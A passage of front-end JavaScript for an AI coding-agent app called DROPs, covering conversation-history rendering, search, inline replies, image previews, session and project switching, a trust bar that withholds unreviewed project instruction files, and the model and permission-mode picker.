      const running = v.busy && turnIndex === d.turns.length - 1;
      const steps = turnGroups.flatMap((el) => [...el.querySelectorAll(':scope > .step-group')]);
      if (running) for (const el of steps) el.classList.add('live');
      else settleSteps(steps, responseParts.length > 0);
      turnGroups = [];
      const turn = d.turns[turnIndex];
      if ((responseParts.length || turn?.result) && !running) {
        const count = Object.keys(turn?.files || {}).length;
        if (turn?.result) {
          place(v, resultCard(v, turn.result, v.histWrapUp, !v.busy && turnIndex === d.turns.length - 1));
          v.histWrapUp = null;
        } else turnEvidenceChips(v, { changes: count });
        place(v, responseFooter(v, turnIndex, responseParts, turnFooterMetrics(turn?.metrics), sources, turn?.steps));
      }
      responseParts = [];
      answers = [];
      sources = [];
    };
    msgs.forEach((m, mi) => {
      const inline = () => {
        if (live) for (const reply of inlineByMessage.get(start + mi) || []) renderSavedInlineReply(v, reply);
      };
      if (m._summaryAck) return;
      if (m.role === 'user') {
        const blocks = typeof m.content === 'string' ? [{ type: 'text', text: m.content }] : m.content;
        const toolResult = blocks.some((b) => b.type === 'tool_result');
        const texts = blocks.filter((b) => b.type === 'text' && !b._toolImage && !(toolResult && /^(?:\[Screenshot described by a vision model|\[an image read earlier was removed|\(The model in use cannot see images|\(The screenshot could not be described:)/.test(b.text)));
        const imgs = blocks.filter((b) => b.type === 'image' && !b._toolImage);
        const shots = blocks.filter((b) => b.type === 'image' && b._toolImage);
        if (shots.length && v.lastCard) v.lastCard.setImages(shots);
        if (m._summary) { group = null; return; }
        const own = ownTexts(texts, live && turnAt.has(start + mi), toolResult);
        // Only a note from DROPs: the answer before it was sent back, so a later one replaces it.
        if (texts.length && !own.length && !toolResult && !texts[0].text.startsWith('[DROPs] The turn stopped early.')) {
          supersedeAnswers(group, answers);
          responseParts.length = Math.max(0, responseParts.length - answers.length);
          answers = [];
        }
        for (const t of own) {
          const steer = t.text.startsWith('[User steering] ');
          if (!steer) {
            footer();
            turnIndex = live ? turnAt.get(start + mi) : undefined;
            prompt = { text: t.text, images: imgs };
            appendTurnScreenshots(v);
            v.turnVerification = null;
          }
          if (!steer && v.histWrapUp) { place(v, wrapUpCard(v, v.histWrapUp, false)); v.histWrapUp = null; }
          const user = appendUser(v, steer ? t.text.slice(16) : t.text, live && !steer ? turnAt.get(start + mi) : null, imgs, steer ? 'Steered mid-run' : null);
          if (steer) user.querySelector('.tag')?.classList.add('steer-history');
          group = null;
        }
        inline();
        return;
      }
      const content = typeof m.content === 'string' ? [{ type: 'text', text: m.content }] : Array.isArray(m.content) ? m.content : [];
      answers = [];
      const lastActivity = content.findLastIndex((b) => isActivityBlock(b.type, b.name));
      const lastServerTool = content.findLastIndex((b) => b.type === 'server_tool_use');
      for (const [index, b] of content.entries()) {
        if (b.type === 'tool_use' && b.name === 'mark_chapter') {
          place(v, chapterEl(b.id, String(b.input?.title || 'Chapter'), String(b.input?.summary || '')));
          group = null;
          continue;
        }
        if (b.type === 'tool_use' && b.name === 'show_visual') {
          if (d.toolMeta[b.id]?.status !== 'done') continue; // one that did not work was replaced by the model
          place(v, visualEl(b.id, String(b.input?.title || ''), String(b.input?.html || '')));
          group = null;
          continue;
        }
        if (b.type === 'text') {
          if (b.text === INTERRUPTED) { place(v, noticeEl('info', 'Stopped by you')); continue; }
          if (b.text.startsWith('[DROPs] The previous turn ended without an answer')) { place(v, noticeEl('info', 'The previous turn ended without an answer')); continue; }
          if (b.text.startsWith(STOPPED_BY_ERROR)) { place(v, noticeEl('alert', b.text.slice(STOPPED_BY_ERROR.length).trim())); continue; }
        }
        if (!group) turnGroups.push(group = makeAssistantGroup(v, false));
        if (b.type === 'text') {
          if (b.text.trim() === '(no response)') { group.appendChild(emptyResponseEl(v, prompt)); continue; }
          if (!b.text.trim()) continue;
          // DROPs' own note under the answer: the result card says it.
          if (d.turns[turnIndex]?.result && /^(?:\n\n> \*\*DROPs:\*\* |\[DROPs\] Not proven)/.test(b.text)) continue;
          const activity = index < lastActivity || index < lastServerTool;
          const md = h('div', activity ? 'md step-note' : 'md chat-answer');
          renderMd(md, b.text, true, d.projectDir);
          (activity ? stepsHost(group) : group).appendChild(md);
          if (!activity) { responseParts.push(b.text); answers.push(md); }
        } else if (b.type === 'thinking' && b.thinking) stepsHost(group).appendChild(thinkingEl(b.thinking, false));
        else if (b.type === 'tool_use') {
          if (b.name === 'todo_write') continue;
          if (b.name === 'wrap_up') { v.histWrapUp = { recap: String(b.input?.recap || ''), ask: String(b.input?.ask || ''), options: (b.input?.options || []).slice(0, 3) }; continue; }
          const meta = d.toolMeta[b.id] || { status: 'done', input: b.input };
          if (meta.screenshot) rememberScreenshot(v, meta.screenshot.label, meta.screenshot.source, meta.screenshot.comparisonId);
          for (const p of meta.pictures || []) rememberScreenshot(v, p.label, p.source, p.comparisonId);
          const c = toolCard(v, b.id, b.name, group);
          v.lastCard = c;
          c.setSummary(meta.summary || summarize(b.name, b.input));
          if (isShellTool(b.name) || b.name === 'start_process') c.setCommand(b.input.command);
          if (b.name.startsWith('mcp__')) c.setCommand(JSON.stringify(b.input));
          if (meta.diff) c.setDiff(meta.diff);
          if (meta.diff && meta.status === 'done') v.turnVerification = null;
          if (isShellTool(b.name) || ['start_process', 'apply_patch'].includes(b.name)) v.turnVerification = null;
          if (live && b.name === 'verify_build' && meta.output && ['done', 'error', 'denied'].includes(meta.status)) {
            v.turnVerification = { card: c, status: meta.status };
          }
          if (b.name === 'task') { (meta.steps || []).forEach((s) => c.addStep(s)); if (meta.output) c.setReport(meta.output); }
          else if (meta.output && !(meta.diff && meta.status === 'done')) c.setOutput(meta.output);
          if (meta.sources) { c.setSources(meta.sources); sources.push(...meta.sources); }
          c.setStatus(meta.status === 'running' || meta.status === 'waiting' ? 'error' : meta.status);
          c.setDuration(meta.durationMs);
          if (meta.recovered) c.el.classList.add('recovered');
          c.collapse(true);
        } else if (b.type === 'server_tool_use') {
          const c = toolCard(v, b.id, b.name, group);
          c.setSummary(b.input?.query || b.input?.url || ''); c.setStatus('done'); c.collapse(true);
          v.lastWeb = c;
        } else if (b.type === 'web_search_tool_result' && Array.isArray(b.content)) {
          v.lastWeb?.setSources(b.content.slice(0, 8));
          sources.push(...b.content);
        }
      }
      inline();
    });
    footer();
  };
  const archive = d.archive || [];
  const pages = [...historyPages(archive, false), ...historyPages(d.messages, true)];
  const last = pages.at(-1);
  const orphanReplies = [...inlineByTurn].filter(([index]) => d.turns[index]?.msgIndex == null).flatMap(([, replies]) => replies);
  if (archive.length + d.messages.length > HISTORY_EAGER_MESSAGES && pages.length > 1) {
    for (const chunk of pages.slice(0, -1)) {
      const el = h('section', 'history-page');
      const placeholder = h('button', 'btn ghost sm history-placeholder', 'Show earlier messages');
      placeholder.type = 'button';
      const chapters = chunk.messages.flatMap((msg) => Array.isArray(msg.content) ? msg.content.filter((block) =>
        block.type === 'tool_use' && block.name === 'mark_chapter').map((block) =>
        ({ id: block.id, title: String(block.input?.title || 'Chapter') })) : []);
      const page = { el, placeholder, chapters, messages: chunk.messages, mounted: false, height: Math.max(150, chunk.messages.length * 90), render: () => {
        renderMsgs(chunk.messages, chunk.live, chunk.start);
        appendTurnScreenshots(v);
        if (v.histWrapUp) place(v, wrapUpCard(v, v.histWrapUp, false));
      } };
      el.style.minHeight = `${page.height}px`;
      placeholder.onclick = () => {
        mountHistoryPage(v, page);
        const focus = el.querySelector('button, a, summary') || el;
        if (focus === el) el.tabIndex = -1;
        focus.focus({ preventScroll: true });
      };
      el.appendChild(placeholder);
      v.historyPages.push(page);
      historyTargets.set(el, { view: v, page });
      place(v, el);
    }
    if (last.live) for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
    renderMsgs(last.messages, last.live, last.start);
    if (!last.live) for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
  } else {
    if (archive.length) renderMsgs(archive, false);
    for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
    renderMsgs(d.messages, true);
  }
  if (!v.busy) appendTurnScreenshots(v);
  // The last turn's next-step box stays usable after a reload.
  if (v.histWrapUp) { place(v, wrapUpCard(v, v.histWrapUp, !v.busy)); v.histWrapUp = null; }
  if (d.messages.length) maybePlanCta(v);
  for (const row of Array.from(v.el.children).slice(0, -12)) {
    if (!row.classList.contains('history-page')) row.classList.add('history-row');
  }
  if (v.id === S.current || v.id === S.split) observeHistory(currentView(), S.views.get(S.split));
}

async function findInConversation(v) {
  const query = await promptText('Find in conversation', 'Search messages and replies', v.chatQuery || '', 'Find');
  if (!query || S.current !== v.id) return;
  const needle = query.toLocaleLowerCase();
  v.chatQuery = query;
  const textOf = (message) => typeof message.content === 'string' ? message.content :
    (message.content || []).filter((block) => block.type === 'text').map((block) => block.text).join('\n');
  const pages = (v.historyPages || []).filter((page) => page.messages.some((message) => textOf(message).toLocaleLowerCase().includes(needle)));
  const matchesIn = (node) => [...node.querySelectorAll('.bubble, .chat-answer, .inline-reply > .md')]
    .filter((element) => element.textContent.toLocaleLowerCase().includes(needle));
  const latest = matchesIn(v.el).filter((element) => !element.closest('.history-page'));
  const targets = [...pages, ...latest];
  if (!targets.length) { toast('No matching message in this conversation.'); return; }
  v.chatMatchIndex = v.lastChatNeedle === needle ? (v.chatMatchIndex + 1) % targets.length : 0;
  v.lastChatNeedle = needle;
  const target = targets[v.chatMatchIndex];
  if (target.el) mountHistoryPage(v, target);
  const found = target.el ? matchesIn(target.el)[0] || target.el : target;
  setChatFollow(v, false);
  found.tabIndex = -1;
  found.focus({ preventScroll: true });
  found.scrollIntoView({ block: 'center' });
  toast(`Match ${v.chatMatchIndex + 1} of ${targets.length}`);
}

function createInlineReply(prompt, images, streaming = true) {
  const wrap = h('div', 'msg msg-assistant inline-reply');
  const md = h('div', streaming ? 'md is-streaming' : 'md');
  const waiting = h('div', 'reply-typing');
  waiting.setAttribute('role', 'status');
  waiting.setAttribute('aria-label', 'DROPs is preparing a reply');
  waiting.innerHTML = '<span class="chat-typing-mark" aria-hidden="true"><i></i><i></i><i></i></span>';
  wrap.append(md, waiting);
  return { wrap, md, text: '', prompt, images, tag: null };
}

function applySteerStatus(tag, type) {
  if (type === 'steer-delivered') {
    tag.classList.add('done');
    tag.innerHTML = icon('check', 'xs') + 'Delivered to the agent';
    tag.title = 'The agent received the instruction. Completion is tracked by the active task.';
  } else if (type === 'steer-resend') {
    tag.innerHTML = icon('list', 'xs') + 'Queued for the next turn';
  } else {
    tag.classList.add('done');
    tag.innerHTML = icon('undo', 'xs') + 'Returned to the message box';
  }
}

function showInlineReplyError(v, entry, message, partial = '') {
  responsePaints.delete(entry.md);
  entry.md.classList.remove('is-streaming');
  if (partial) renderMd(entry.md, partial, true, v.data.projectDir);
  const failure = h('div', 'inline-reply-error');
  const status = h('span', '', partial ? `Incomplete reply. ${message}` : message);
  status.setAttribute('role', 'status');
  const retry = h('button', 'ui-text-btn', 'Retry reply');
  retry.type = 'button';
  retry.onclick = () => {
    retry.remove();
    sendInlineReply(v, entry.prompt, entry.images);
  };
  failure.append(status, retry);
  entry.wrap.append(failure);
  if (entry.tag) entry.tag.textContent = 'Reply failed';
  autoScroll(v);
}

function renderSavedInlineReply(v, reply) {
  appendUser(v, reply.prompt, null, reply.images || []);
  const active = !!v.activeInlineIds?.has(reply.replyId);
  const entry = createInlineReply(reply.prompt, reply.images || [], active);
  const { wrap, md } = entry;
  wrap.dataset.inlineId = reply.replyId;
  if (reply.error) showInlineReplyError(v, entry, reply.error, reply.partial);
  else if (reply.text) renderMd(md, reply.text, true, v.data.projectDir);
  else if (active) (v.inlineReplies ||= new Map()).set(reply.replyId, entry);
  else showInlineReplyError(v, entry, 'DROPs closed before this reply finished.', reply.partial);
  place(v, wrap);
}

function noticeEl(ic, text) {
  const n = h('div', 'notice');
  n.innerHTML = `${icon(ic, 'xs')}<span class="notice-txt">${esc(text)}</span>`;
  return n;
}
function upsertNotice(v, key, ic, text) {
  if (!v.coalescedNotices) v.coalescedNotices = new Map();
  const prev = v.coalescedNotices.get(key);
  if (prev && prev.el?.isConnected) {
    prev.count += 1;
    prev.log.push(text);
    prev.el.innerHTML = `${icon(ic, 'xs')}<span class="notice-txt">${esc(`${text} (${prev.count}×)`)}</span>`;
    prev.el.title = prev.log.join('\n');
    return prev.el;
  }
  const el = noticeEl(ic, text);
  el.title = text;
  v.coalescedNotices.set(key, { el, count: 1, log: [text] });
  return place(v, el);
}

function appendUser(v, text, turnIndex, images = [], tag = null) {
  const wrap = h('div', 'msg-user');
  wrap._prompt = { text, images };
  if (images.length) {
    const im = h('div', 'imgs');
    for (const b of images) {
      const i = h('img');
      i.src = `data:${b.source.media_type};base64,${b.source.data}`;
      i.alt = 'Attached image';
      const open = h('button', 'chat-user-image'); open.type = 'button';
      open.setAttribute('aria-label', `View attached image ${im.childElementCount + 1}`);
      open.onclick = () => openImageLightbox(i, open);
      open.appendChild(i); im.appendChild(open);
    }
    wrap.appendChild(im);
  }
  wrap.appendChild(h('div', 'bubble', text));
  if (tag) { const t = h('span', 'tag'); t.innerHTML = icon('zap', 'xs') + esc(tag); wrap.appendChild(t); }
  if (turnIndex != null) addRewind(v, wrap, turnIndex);
  return place(v, wrap);
}
function addRewind(v, wrap, turnIndex) {
  (v.turnPrompts ||= new Map()).set(turnIndex, wrap._prompt);
  const tools = h('div', 'tools');
  const r = h('button', 'btn ghost sm'); r.innerHTML = icon('undo', 'xs') + 'Rewind'; r.title = 'Restore files and conversation to just before this message';
  r.onclick = () => rewind(v, turnIndex);
  const c = h('button', 'btn ghost sm'); c.innerHTML = icon('copy', 'xs'); c.title = 'Copy message';
  c.onclick = async () => {
    try { await navigator.clipboard.writeText($('.bubble', wrap).textContent); toast('Copied'); }
    catch { toast('Could not copy this message.'); }
  };
  tools.append(r, c);
  wrap.prepend(tools);
}

async function copyImageElement(imgEl) {
  if (!imgEl?.src) return false;
  try {
    const canvas = document.createElement('canvas');
    canvas.width = imgEl.naturalWidth || imgEl.width || 1;
    canvas.height = imgEl.naturalHeight || imgEl.height || 1;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(imgEl, 0, 0);
    const blob = await new Promise((resolve) => canvas.toBlob(resolve, 'image/png'));
    if (!blob || typeof ClipboardItem === 'undefined') throw new Error('ClipboardItem unavailable');
    await navigator.clipboard.write([new ClipboardItem({ 'image/png': blob })]);
    toast('Image copied');
    return true;
  } catch {
    try {
      await navigator.clipboard.writeText(imgEl.src);
      toast('Image data URL copied');
      return true;
    } catch {
      toast('Could not copy image');
      return false;
    }
  }
}

function openImageLightbox(imgEl, trigger) {
  const previous = $('.img-lightbox');
  previous?.querySelector('.img-lightbox-close')?.click();
  const box = h('div', 'img-lightbox');
  box.setAttribute('role', 'dialog');
  box.setAttribute('aria-modal', 'true');
  box.setAttribute('aria-label', 'Image preview');
  const full = h('img');
  full.src = imgEl.src;
  full.alt = imgEl.alt || 'Chat image';
  const bar = h('div', 'img-lightbox-bar');
  const copyBtn = h('button', 'btn primary sm');
  copyBtn.type = 'button';
  copyBtn.innerHTML = `${icon('copy', 'xs')} Copy image`;
  copyBtn.onclick = () => copyImageElement(full);
  const closeBtn = h('button', 'btn ghost sm img-lightbox-close');
  closeBtn.type = 'button';
  closeBtn.textContent = 'Close';
  const close = () => { box.remove(); document.removeEventListener('keydown', onEsc, true); release(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.stopPropagation(); close(); } };
  closeBtn.onclick = close;
  box.onclick = (e) => { if (e.target === box) close(); };
  bar.append(copyBtn, closeBtn);
  box.append(full, bar);
  document.body.appendChild(box);
  const release = trapFocus(box, trigger);
  document.addEventListener('keydown', onEsc, true);
}

// Delegated click handler for images inside assistant markdown/tool outputs + reliable Ctrl+C copy in chat.
document.addEventListener('click', (e) => {
  const img = (/** @type {Element} */ (e.target))?.closest?.('#threads .tool-shots img, #threads .md img');
  if (img && !img.closest('.chat-screenshot-open')) openImageLightbox(img);
});
document.addEventListener('keydown', (e) => {
  if ((e.ctrlKey || e.metaKey) && !e.shiftKey && !e.altKey && e.key.toLowerCase() === 'c') {
    if ((/** @type {Element} */ (e.target))?.closest?.('input, textarea, [contenteditable], .monaco-editor, .xterm')) return;
    const sel = window.getSelection?.()?.toString();
    if (sel) navigator.clipboard?.writeText(sel).catch(() => {});
  }
});

// ---------- sessions ----------
async function openSession(id) {
  let v = S.views.get(id);
  if (!v) {
    const data = await api.loadSession(id);
    if (!data) return;
    if (data.projectDir !== S.project) await setProject(data.projectDir, true);
    v = makeView(data);
  } else if (v.data.projectDir !== S.project) await setProject(v.data.projectDir, true);
  S.current = id;
  S.unread?.delete(id);
  if (S.lens === 'mission') setLens('default');
  showCurrent();
  Panels.renderSessions(false);
}
async function newSession() {
  if (!S.project) { const p = await api.openProject(); if (!p) return; await setProject(p); }
  const o = currentOpts();
  const data = await api.newSession(S.project, { model: usableModel(o.model || S.settings.defaultModel), effort: o.effort, mode: o.mode });
  const v = makeView(data);
  S.current = v.id;
  showCurrent();
  Panels.renderSessions();
  $('#input').focus();
}
function showCurrent() {
  const v = currentView();
  syncComposerDraft(v);
  const side = S.split && S.split !== S.current ? S.views.get(S.split) : null;
  if (!side) S.split = null;
  $('#threads').classList.toggle('split', !!side);
  for (const x of S.views.values()) {
    x.el.hidden = x !== v && x !== side;
    x.el.classList.toggle('split-side', x === side);
    x.el.classList.toggle('split-main', !!side && x === v);
    // Clicking the side session makes it the one you work in (the other moves to the side).
    x.el.onclick = x === side ? () => { const was = S.current; S.current = side.id; S.split = was; showCurrent(); } : null;
  }
  observeHistory(v, side);
  renderToc(v);
  renderBrowserPane(v, false);
  const empty = !v || (!v.data.messages.length && !v.data.archive?.length && !v.busy);
  document.body.classList.toggle('is-home', empty && !side);
  // In split view the home screen would cover both sessions: an empty session shows a short hint instead.
  $('#hero').hidden = !empty || !!side;
  if (empty && !side) Panels.renderHero();
  else Panels.renderStageHeader?.(S.activeStageTab || 'browser');
  if (v) v.el.classList.toggle('split-empty', !!side && empty);
  $('#sessionTitle').textContent = v ? v.data.title : '';
  const d = v?.data || { model: S.settings.defaultModel, effort: S.settings.effort, mode: S.settings.mode };
  if (keepChosenModel(d.model)) fillModelSelect($('#modelSel'));
  $('#modelSel').value = v ? d.model : usableModel(d.model);
  if (!$('#modelSel').value) $('#modelSel').value = usableModel(d.model);
  $('#effortSel').value = d.effort || 'high';
  setMode(d.mode || 'ask');
  syncPills(); updateComposer(); updateCtx();
  renderMissionBar(v); updateFloatIsland(); renderApprovalDock(); renderVerificationStatus(v);
  renderQueue();
  renderCrashRecoveryBanner(v);
  Panels.renderSessions(false); Panels.renderPlan(); Panels.renderToolActivity(); Panels.renderProof(); Panels.renderChanges(); Panels.renderUsage(); Panels.renderProcs(); Panels.renderStatus(); Panels.refreshTreeMarks();
  if (!$('#problemsBody').hidden && $('#problemsBody').dataset.project !== (S.project || '')) Panels.renderProblems?.();
  else Panels.renderProblemEvidence();
  if (S.lens === 'mission') Panels.renderMissionDeck?.();
  if ($('#mapBody') && !$('#mapBody').hidden) Panels.renderMap?.();
  syncChatScroll(v);
}

async function setProject(p, keepSession) {
  const ok = await api.useProject(p);
  if (!ok) { toast('Folder not found: ' + p); return; }
  const changedProject = S.project && S.project !== p;
  S.project = p;
  if (changedProject) {
    S.bit = null;
    S.bitPending = null;
    S.git = null;
  }
  if (changedProject && typeof Editor !== 'undefined') Editor.closeAll?.(true);
  S.settings = await api.getSettings();
  $('#projectName').textContent = baseName(p);
  $('#projectBtn').title = p;
  if (!keepSession) { const cur = currentView(); if (!cur || cur.data.projectDir !== p) S.current = null; }
  showCurrent();
  await Promise.allSettled([
    loadCustomCommands(),
    Panels.loadTree(),
    Panels.refreshGit(),
    Panels.renderSessions(true),
    renderTrustBar(),
  ]);
}

// A project's instruction files (AGENTS.md, DROPs.md, …) and skills reach the agent only after the
// user trusts that exact content. This bar says what is waiting and asks main for the native review.
async function renderTrustBar() {
  const bar = $('#trustBar');
  if (!bar) return;
  const project = S.project;
  let st = null;
  try { st = project ? await api.trustStatus(project) : null; } catch { st = null; }
  if (project !== S.project) return;
  bar.replaceChildren();
  const files = st && !st.instructions?.trusted ? st.instructions.files || [] : [];
  const skills = st?.skills || [];
  if ((!files.length && !skills.length) || S.trustBarDismissed === project) { bar.hidden = true; return; }
  const text = h('span', 'trust-text');
  const parts = [];
  if (files.length) parts.push(`instruction files (${files.slice(0, 3).join(', ')}${files.length > 3 ? `, +${files.length - 3}` : ''})`);
  if (skills.length) parts.push(`${skills.length} skill${skills.length === 1 ? '' : 's'}`);
  text.textContent = `The agent is not using this project's ${parts.join(' and ')} until you review and trust them.`;
  bar.append(text);
  const actions = h('span', 'trust-actions');
  const button = (label, title, run) => {
    const b = h('button', 'btn sm', label); b.type = 'button'; b.title = title;
    b.onclick = async () => {
      b.disabled = true;
      try {
        const r = await run();
        if (r?.error) toast(r.error);
      } catch (e) { toast(e.message); }
      await renderTrustBar();
    };
    return b;
  };
  if (files.length) actions.append(button('Review instructions', 'Shows the file list and hash in a system dialog before trusting', () => api.trustInstructions(project)));
  for (const k of skills.slice(0, 3)) {
    actions.append(button(`${k.integrity === 'modified' ? 'Re-trust' : 'Trust'} skill: ${k.name}`, `${k.description || ''}\n${k.file}`, () => api.skillsTrust(k.file, k.sha256)));
  }
  const close = h('button', 'icon-btn'); close.type = 'button'; close.title = 'Hide for this project'; close.setAttribute('aria-label', 'Hide');
  close.innerHTML = icon('x', 'xs');
  close.onclick = () => { S.trustBarDismissed = project; bar.hidden = true; };
  actions.append(close);
  bar.append(actions);
  bar.hidden = false;
}

async function pickProject() { const p = await api.openProject(); if (p) await setProject(p); }
async function openScratchProject() {
  try {
    const project = await api.createScratchProject();
    await setProject(project);
  } catch (error) { toast(`Could not create a scratch project: ${error.message}`); }
}

// ---------- composer ----------
function modelUsable(x) {
  if (!x || x.id.startsWith('__') || x.disabled) return false;
  if (x.provider === 'Gemini') return !!S.settings?.hasGemini;
  if (x.provider === 'Claude') return !!S.settings?.hasAnthropic;
  if (x.provider === 'Auto') {
    return !!S.settings?.hasKey || !!(S.info?.models || []).some((m) => !m.id.startsWith('__') && m.id !== 'auto' && !m.disabled && m.provider !== 'Auto' && modelUsable(m));
  }
  return true; // local & configured OpenAI-compatible models
}
/**
 * A server that is off or slow returns no model list. The chosen model stays in the picker then, marked as not
 * reachable: replacing it would lose the user's choice, and the next change would save the replacement.
 */
function keepChosenModel(id) {
  const models = S.info?.models || [];
  if (!id || models.some((m) => m.id === id)) return false;
  const pid = id.startsWith('claude') ? 'anthropic' : id.includes(':') ? id.slice(0, id.indexOf(':')) : '';
  // Each group without a working list starts with a status row. An Ollama that runs has a true list: not kept there.
  const at = pid ? models.findIndex((m) => m.id === (pid === 'ollama' ? '__ollama:stopped' : `__${pid}:catalog`)) : -1;
  if (at < 0) return false;
  models.splice(at + 1, 0, { id, label: id.slice(id.indexOf(':') + 1), provider: models[at].provider, note: S.settings?.uiLanguage === 'bn' ? 'এখন পাওয়া যাচ্ছে না' : 'not reachable now' });
  return true;
}
function usableModel(id) {
  const models = S.info?.models || [];
  const ok = modelUsable;
  const m = models.find((x) => x.id === id);
  if (m && ok(m)) return id;
  return (models.find(ok) || m || models[0])?.id || id || 'auto';
}
function syncPills() {
  const m = (S.info?.models || []).find((x) => x.id === $('#modelSel').value);
  $('#modelLabel').textContent = m ? m.label : $('#modelSel').value;
  $('#effortLabel').textContent = $('#effortSel').value;
  const mode = $('#modeSeg button.on')?.dataset.mode || 'ask';
  $('#optsLabel').textContent = `${MODES[mode]?.label || ({ ask: 'Ask first', 'auto-edit': 'Auto edit' }[mode] || 'Read only')} · ${$('#effortSel').value}`;
  $('#optsBtn').classList.toggle('warn', mode === 'yolo');
  const hm = $('#homeModelBtn');
  if (hm) {
    const model = $('#modelSel').value;
    const label = model === 'auto' ? 'Auto · cost-optimized' : m?.label || model;
    hm.textContent = model === 'fusion' ? 'Fusion' : label;
    hm.title = label;
  }
}
const MODES = {
  plan: { label: 'Read only', icon: 'eye', desc: 'Looks and plans, changes nothing', detail: 'Inspect files and plan.' },
  sandbox: { label: 'Sandbox', icon: 'box', desc: 'Runs in Docker, asks you first', detail: 'Run commands in Docker with approval prompts.' },
  'auto-review': { label: 'Auto review', icon: 'shieldCheck', desc: 'Runs safe Docker checks, blocks risky', detail: 'Approve routine Docker checks. Block risky commands.' },
  yolo: { label: 'Full auto', icon: 'zap', desc: 'Edits and runs, asks only for desktop', detail: 'Edit and run routine commands automatically. Desktop access asks first.' },
};
const EFFORT_DESCS = {
  low: 'Fastest, minimal reasoning',
  medium: 'Balanced speed and depth',
  high: 'Deeper analysis for harder tasks',
  xhigh: 'Thorough multi-step reasoning',
  max: 'Maximum reasoning depth',
};
function setMode(mode) {
  $$('#modeSeg button').forEach((b) => b.classList.toggle('on', b.dataset.mode === mode));
  if ($('#optsLabel')) syncPills();
  const hmd = $('#homeModeBtn');
  if (hmd) {
    const eff = $('#effortSel')?.value || S.settings?.effort || 'high';
    hmd.textContent = `${MODES[mode]?.label || ({ ask: 'Ask first', 'auto-edit': 'Auto edit' }[mode] || 'Read only')} · ${eff}`;
  }
}
let closeModelMenu;
function openModelMenu(anchor = $('#homeModelBtn')) {
  if (closeModelMenu) { closeModelMenu(); return; }
  closeOptsMenu();
  const sel = $('#modelSel');
  const composer = $('.composer-wrap');
  const titlebar = $('.titlebar');
  if (!sel || !composer || !anchor) return;
  const menu = h('div', 'opts-menu home-model-menu');
  menu.setAttribute('role', 'dialog');
  menu.setAttribute('aria-label', 'Select model');
  const groups = [...sel.children].filter((el) => el.tagName === 'OPTGROUP');
  const searchWrap = h('div', 'mm-search');
  searchWrap.innerHTML = `${icon('search', 'xs mm-search-ic')}<input type="text" class="mm-search-input" placeholder="Search models…" aria-label="Search models" />`;
  const searchInput = $('input', searchWrap);
  menu.appendChild(searchWrap);

  const listWrap = h('div', 'mm-list');
  menu.appendChild(listWrap);

  const makeRow = (opt) => {
    const btn = h('button', 'om-row' + (opt.value === sel.value ? ' on' : ''));
    btn.type = 'button';
    btn.disabled = opt.disabled;
    btn.title = opt.textContent;
    btn.dataset.label = `${opt.textContent || ''} ${opt.value}`.toLowerCase();
    btn.innerHTML = `<span class="om-text"><b></b></span>${opt.value === sel.value ? icon('check', 'sm om-check') : ''}`;
    $('b', btn).textContent = opt.textContent;
    btn.onclick = () => {
      sel.value = opt.value;
      sel.dispatchEvent(new Event('change'));
      const hm = $('#homeModelBtn');
      if (hm) hm.textContent = opt.value === 'auto' ? 'Auto · cost-optimized' : opt.textContent;
      closeModelMenu?.(true);
    };
    return btn;
  };

  const groupEls = [];
  if (groups.length) {
    for (const grp of groups) {
      const opts = [...grp.children];
      if (!opts.length) continue;
      const hasActive = opts.some((o) => o.value === sel.value);
      const isAuto = grp.label.toLowerCase() === 'auto';
      const sec = h('div', 'mm-group' + (hasActive || isAuto ? ' open' : ''));
      const head = h('button', 'mm-group-head');
      head.type = 'button';
      head.innerHTML = `${icon('chevronRight', 'xs mm-chev')}<span class="mm-group-name"></span><span class="mm-group-count">${opts.filter((o) => !o.value.startsWith('__')).length}</span>`;
      $('.mm-group-name', head).textContent = grp.label;
      head.setAttribute('aria-expanded', sec.classList.contains('open') ? 'true' : 'false');
      const body = h('div', 'mm-group-body');
      for (const opt of opts) body.appendChild(makeRow(opt));
      const group = { sec, head, body, label: grp.label.toLowerCase(), expanded: hasActive || isAuto };
      head.onclick = () => {
        const next = !sec.classList.contains('open');
        sec.classList.toggle('open', next);
        head.setAttribute('aria-expanded', next ? 'true' : 'false');
        if (!searchInput.value.trim()) group.expanded = next;
      };
      sec.append(head, body);
      listWrap.appendChild(sec);
      groupEls.push(group);
    }
  } else {
    listWrap.appendChild(h('div', 'om-title', 'Model'));
    for (const opt of [...sel.options]) {
      listWrap.appendChild(makeRow(opt));
    }
  }

  const emptyEl = h('div', 'mm-empty', 'No matching models');
  emptyEl.hidden = true;
  listWrap.appendChild(emptyEl);

  searchInput.oninput = () => {
    const q = searchInput.value.trim().toLowerCase();
    listWrap.scrollTop = 0;
    let anyVisible = false;
    if (groupEls.length) {
      for (const g of groupEls) {
        const rows = [...g.body.querySelectorAll('.om-row')];
        const groupMatch = q && g.label.includes(q);
        let matchCount = 0;
        for (const r of rows) {
          const hit = !q || groupMatch || (r.dataset.label || '').includes(q);
          r.hidden = !hit;
          if (hit) matchCount++;
        }
        g.sec.hidden = matchCount === 0;
        const expanded = q ? matchCount > 0 : g.expanded;
        g.sec.classList.toggle('open', expanded);
        g.head.setAttribute('aria-expanded', String(expanded));
        if (matchCount > 0) anyVisible = true;
      }
    } else {
      for (const r of listWrap.querySelectorAll('.om-row')) {
        const hit = !q || (r.dataset.label || '').includes(q);
        r.hidden = !hit;
        if (hit) anyVisible = true;
      }
    }
    emptyEl.hidden = anyVisible;
  };
  searchInput.onkeydown = (e) => {
    if (e.key === 'Enter') {
      const first = [...listWrap.querySelectorAll('.om-row:not(:disabled)')].find((r) => !r.hidden && r.getClientRects().length);
      if (first) { e.preventDefault(); first.click(); }
    }
  };

  const footer = h('div', 'mm-footer');
  const refresh = h('button', 'icon-btn mm-refresh');
  refresh.type = 'button';
  refresh.title = 'Refresh model catalogs';
  refresh.setAttribute('aria-label', refresh.title);
  refresh.innerHTML = icon('refresh', 'sm');
  refresh.onclick = async () => {
    refresh.disabled = true;
    refresh.setAttribute('aria-busy', 'true');
    try {
      await reloadModels(true);
      if (!menu.isConnected) return;
      const search = searchInput.value;
      closeModelMenu?.();
      openModelMenu(anchor);
      const nextSearch = $('.mm-search-input');
      if (nextSearch) { nextSearch.value = search; nextSearch.dispatchEvent(new Event('input')); }
    } catch (e) { toast(e.message || 'Could not refresh models'); }
    finally { refresh.disabled = false; refresh.removeAttribute('aria-busy'); }
  };
